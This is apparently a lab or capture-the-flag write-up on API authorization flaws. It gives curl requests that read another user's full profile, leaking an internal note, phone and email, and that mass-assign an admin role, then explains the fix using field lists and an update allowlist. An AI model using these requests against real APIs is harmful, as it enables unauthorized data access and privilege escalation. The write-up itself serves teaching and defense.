# API3: Broken Object Property Level Authorization

**Hint:** Look at someone else's profile. Then try sending fields to `PATCH /api/v2/users/me` that the
docs don't list.

## Exploit

Excessive data exposure: the profile endpoint returns the whole database row.

```bash
curl -s http://127.0.0.1:8000/api/v2/users/ben -H "Authorization: Bearer $T"
```

`support_note` is an internal note with the flag; `phone` and `email` leak too.

Mass assignment: the update endpoint writes whatever fields you send.

```bash
curl -s -X PATCH http://127.0.0.1:8000/api/v2/users/me -H "Authorization: Bearer $T" \
  -H 'Content-Type: application/json' -d '{"kyc_tier": 3, "role": "admin"}'
```

## Why it works

Both halves trust the client to know which properties it may see or set. A web app that only shows
the name doesn't stop anyone from reading the raw response, or from sending extra fields.

## Fix

`routes/core.py`:
- Responses are built from explicit field lists (`PUBLIC_PROFILE`, `OWN_PROFILE`), never from the row.
- Updates accept an allowlist (`EDITABLE`). Anything else is refused with `422` naming the fields, so
  honest clients learn what went wrong instead of having their input silently dropped.
